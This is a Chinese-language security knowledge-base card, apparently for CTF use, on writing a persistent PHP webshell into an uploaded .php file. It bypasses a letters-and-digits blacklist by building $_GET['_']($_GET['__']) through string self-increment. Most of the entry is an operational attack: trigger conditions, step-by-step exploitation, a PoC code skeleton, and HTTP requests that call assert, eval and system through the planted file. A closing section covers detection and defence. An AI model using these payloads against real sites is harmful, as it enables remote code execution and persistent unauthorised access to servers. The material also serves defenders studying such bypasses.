---
id: web-php-rce-no-alnum-self-increment-webshell-file-write
title: 黑名单参数被写入 PHP 文件形成持久化 webshell：用自增拼出 $_GET['_']($_GET['__']) 绕过无字母数字过滤
type: scenario
domain: web
path: web/php/rce
technique: php-no-alnum-self-increment-webshell-write
tags:
- php
- rce
- no-alnum
- self-increment
- webshell
- file-write
- waf-bypass
- variable-function
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1221
  verified_at: '2026-12-14T06:08:16+08:00'
  notes: 已对照原文及5张图片核对；修正种子二PHP版本适用性表述（PHP 7.2+字符串偏移自增直接Fatal error，本机实测）；写入文件场景与eval直执行既有卡非同链，去重成立
url: /docs/web/php/rce/web-php-rce-no-alnum-self-increment-webshell-file-write/
draft: false
kb_aliases:
- 无字母数字 webshell 落盘
- ArrayArray 自增种子
- 空字符串自增种子
- 变量函数 webshell 写入
- file_put_contents 写马绕过字符黑名单
- 加号 %2b 编码
---

## 一句话结论

当程序把用户参数原样写入 `.php` 文件、且只做"禁止字母数字"的字符黑名单时，可以在参数里只用 `$ _ [ ] . = ; ( ) ' +` 与自增运算符拼出 `$_GET['_']($_GET['__'])` 或 `assert($_POST['_'])` 这类动态调用代码，随文件落盘成为持久化 webshell，之后通过 URL/POST 参数提供函数名与参数执行任意代码。

## 原理

- **落盘即代码**：`file_put_contents("uploads/<rand>.php", "<?php ".$data)` 把参数内容写进可访问的 PHP 文件；过滤只检查参数文本中的字符，不检查语义，因此参数只要"不含被禁字符"即可成为可执行代码。
- **自增造字母**：PHP 的 `++` 对字符串按字典序自增（`'A'→'B'…'Z'→'AA'`，`'a'→'b'…'z'→'aa'`），对字符串拼接可先得到字母种子再逐次自增，逐个"长"出所需字符，全程不需要写字母。
- **种子一（数组转字符串）**：`$_=[].[]` 把两个空数组拼接，PHP 把数组转字符串得到 `"ArrayArray"`；`$_=$_['']`（空下标等价 0）取首字符 `'A'`；随后 `++$_` 依次得到 `B、C、…`，拼出 `_GET` 所需的 `G/E/T`（`_` 本身是允许字符，可直接写）。
- **种子二（空字符串偏移自增，原文第二种 payload）**：`$_=''; $_[+$_]++;` 后以 `$_[+'']` 取种子字符再逐次自增，拼出 `assert` 与 `_POST`，落盘为 `assert($_POST['_'])`（原文注释处写作 array 系笔误）。该写法依赖 PHP 5 的字符串自增语义（原文环境 PHP 5.4.45）；PHP 7.2+ 实测对字符串偏移自增直接 Fatal error，需按目标版本验证。
- **变量变量取超全局**：`${'_'.$__}` 用拼接出的名字访问超全局变量（如 `$_GET`）；`${'_'.$__}[_]` 即 `$_GET['_']`，作为可变函数名被调用，参数为 `${'_'.$__}[__]`（`$_GET['__']`）。等价于 `$_GET['_']($_GET['__'])`。
- **URL 传输细节**：`+` 在 URL 解码中会变成空格，payload 中的自增运算符必须先编码为 `%2b`；同时删除所有空格与换行（否则被黑名单拦截或改变语义）。
- **持久化与利用分离**：与 eval 直接执行不同，本场景分两步：先写文件（绕过写入前的字符过滤），再请求生成的文件，用 `?_=assert&__=eval($_POST[c])` 或 `_=phpinfo` 提供动态函数与参数。

## 触发条件

- 存在把用户输入写入 `.php` 文件的功能（file_put_contents、日志写文件、模板写入等），文件名/路径可预知或由响应回显。
- 写入前只做字符黑名单过滤（禁字母、数字及部分符号），未做内容语义检测。
- 允许字符包含 `$ _ [ ] . = ; ( ) ' +` 等（自增 payload 所需最小集合）。
- 生成的 webshell 可被 HTTP 访问，且 PHP 版本支持所用构造：种子一（数组转字符串自增）在 PHP 5/7 可用；种子二（空字符串偏移自增）仅 PHP 5.x 可用（PHP 7.2+ 直接 Fatal error）；PHP 8 对动态调用与未定义常量更严格，需按版本验证。

## 利用步骤

1. 通读过滤逻辑，列出允许字符；确认写入点与文件名生成规则（如 32 位随机名 + `.php`，可从响应链接取得）。
2. 构造自增 payload 拼出 `$_GET['_']($_GET['__'])`（或 `assert($_POST['_'])`），把 `+` 全部替换为 `%2b`，去除空白。
3. 提交参数触发写文件，记录返回的 `uploads/<rand>.php` 链接。
4. 请求 webshell：`/uploads/<rand>.php?_=assert&__=eval($_POST[c])`，POST `c=phpinfo();` 验证执行；或 `?_=system&__=id`（若 `assert` 在目标版本可用/被禁）。
5. 连接管理工具或继续利用；PHP 7.2+ 已移除 `assert` 的字符串求值形式，优先用 `$_GET['_']($_GET['__'])` 形态传任意函数名。

## PoC

```php
<?php
// 写入文件的 payload 骨架（种子一）：拼出 $_GET['_']($_GET['__'])
$_=[].[];            // "ArrayArray"
$__='';
$_=$_[''];           // 'A'
$_=++$_; $_=++$_; $_=++$_; $_=++$_;   // E
$__.=$_;             // 'E'
$_=++$_; $_=++$_; $__=$_.$__;         // 'G'.'E' = "GE"
// ……继续自增得到 T，$__.=$_ 后为 "GET"
${'_'.$__}[_](${'_'.$__}[__]);        // $_GET['_']($_GET['__']);
```

```http
GET /index.php?c=<上述代码的 URL 编码，+ 写成 %2b> HTTP/1.1
# 响应返回 uploads/<rand>.php 链接后：
GET /uploads/<rand>.php?_=assert&__=eval($_POST[c]) HTTP/1.1
# POST: c=phpinfo();
```

## 变体与关联

- 变体（种子二）：`$_=''; $_[+$_]++;` 取 `$_[+'']` 为种子后自增拼出 `assert` 与 `_POST`，落盘为 `assert($_POST['_'])`，POST `_=phpinfo()` 即可（仅 PHP 5.x 有效）。
- 变体（其他无字母数字构造）：异或法见 [[web-php-rce-no-alnum-xor-encoded-string-construction]]；取反法见 [[web-php-rce-no-alnum-bitwise-not-chinese-char]]；按位或见 [[web-php-rce-no-alnum-bitwise-or-string-construction]]；eval 场景的自增调用见 [[web-php-rce-no-alnum-self-increment-variable-function]]。
- 边界：PHP 8 动态函数调用/未定义常量语义变化；`disable_functions` 禁用目标函数；上传目录禁止执行；文件名不可预测且不回显时需先解决定位问题。

## 检测与防御

- 检测：请求参数中出现高密度 `$`、`_`、`[`、`]`、`%2b`、`++` 且几乎无字母数字；uploads 目录出现新 `.php` 文件；随后对该文件的请求带 `?_=`、`__=` 等异常参数名。
- 防御：禁止把用户输入写入可执行目录（上传目录 `php_flag engine off`/无执行权限）；对写入内容做语义检测（是否含 `<?php`、动态调用、变量变量）而非字符黑名单；改用白名单字符集与固定模板。
